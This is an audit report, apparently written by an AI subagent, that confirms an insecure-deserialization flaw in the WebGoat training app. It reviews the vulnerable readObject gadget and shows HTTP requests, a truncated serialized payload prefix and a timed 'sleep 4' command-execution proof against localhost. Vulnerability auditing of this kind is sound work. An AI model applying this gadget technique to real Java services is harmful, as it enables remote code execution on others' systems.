# H7 Independent Audit — Insecure Deserialization

**Hypothesis:** Deserialization lesson endpoint base64-decodes user-controlled data and passes it to `ObjectInputStream.readObject`, allowing attacker-controlled deserialized objects to affect program behavior.

**Class:** insecure-deserialization  
**Location:** `lessons/deserialization` → `POST /WebGoat/InsecureDeserialization/task`  
**Auditor:** independent-subagent (did not read verifier evidence)  
**Result:** **audited-confirmed**

---

## Source review (independent)

`InsecureDeserializationTask.completed` (`targets/webgoat/.../InsecureDeserializationTask.java`):

- Accepts request param `token`
- Base64-decodes (after `-`/`_` URL-safe fixup)
- Passes bytes to `new ObjectInputStream(...).readObject()` with **no allowlist / filter**
- Type-checks result; success path requires instance of `VulnerableTaskHolder` and a wall-clock delay of 3–7 seconds around `readObject`

`VulnerableTaskHolder.readObject` (`targets/webgoat/.../VulnerableTaskHolder.java`):

- Calls `defaultReadObject()` then, for `taskAction` starting with `sleep` or `ping` (length &lt; 22), runs `Runtime.getRuntime().exec(taskAction)`
- Also enforces a 10-minute freshness window on `requestedExecutionTime` (`LocalDateTime`, no zone)

This is a classic insecure-deserialization RCE gadget path (command execution during deserialize).

---

## Independent reproduction

### Setup

1. Registered/logged in to WebGoat at `http://localhost:8280/WebGoat` (session cookie).
2. Compiled a minimal twin of `VulnerableTaskHolder` (`serialVersionUID = 2`, same fields) and a serializer under OpenJDK 17; emitted Base64 Java serialization stream.

### Test A — arbitrary object accepted by sink

**Request:**

```http
POST /WebGoat/InsecureDeserialization/task HTTP/1.1
Host: localhost:8280
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=…

token=<base64 of ObjectOutputStream.writeObject("audit-marker-string-object")>
```

**Response (HTTP 200, ~10ms):**

```json
{
  "lessonCompleted" : false,
  "feedback" : "That is not the VulnerableTaskHolder object. However a plain String is harmless. Let's try again with the right object.",
  "assignment" : "InsecureDeserializationTask",
  "attemptWasMade" : true
}
```

**Interpretation:** Server fully deserialized a user-supplied `java.lang.String` via `readObject` and branched on type — sink is live and accepts attacker-chosen serial streams, not only `VulnerableTaskHolder`.

### Test B — gadget executes during deserialize

Built `VulnerableTaskHolder(taskName="audit-task", taskAction="sleep 4")` with `requestedExecutionTime` adjusted for container clock/timezone skew relative to host (host PDT; working offset put wall time near `2026-08-03T17:33:29`).

**Request:**

```http
POST /WebGoat/InsecureDeserialization/task HTTP/1.1
Host: localhost:8280
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=…

token=<base64 serialized VulnerableTaskHolder with taskAction=sleep 4>
```

Payload prefix (Java serialization magic + class name):

```
rO0ABXNyADFvcmcuZHVtbXkuaW5zZWN1cmUuZnJhbWV3b3JrLlZ1bG5lcmFibGVUYXNrSG9sZGVyAAAA…
```

**Response (HTTP 200, curl `time_total` ≈ 4.015s):**

```json
{
  "lessonCompleted" : true,
  "feedback" : "Congratulations. You have successfully completed the assignment.",
  "assignment" : "InsecureDeserializationTask",
  "attemptWasMade" : true
}
```

**Interpretation:**

- `lessonCompleted: true` means the server measured a 3–7s delay spanning `readObject` (code path after successful cast to `VulnerableTaskHolder`).
- Observed ~4s request latency matches `sleep 4` executed inside `VulnerableTaskHolder.readObject` via `Runtime.exec`.
- Therefore attacker-controlled serialized data both deserializes and drives OS command execution.

---

## Verdict

**audited-confirmed.** Independently reproduced: (1) unfiltered `ObjectInputStream.readObject` on user base64 input; (2) attacker-crafted `VulnerableTaskHolder` causes timed command execution during deserialization, yielding lesson success.
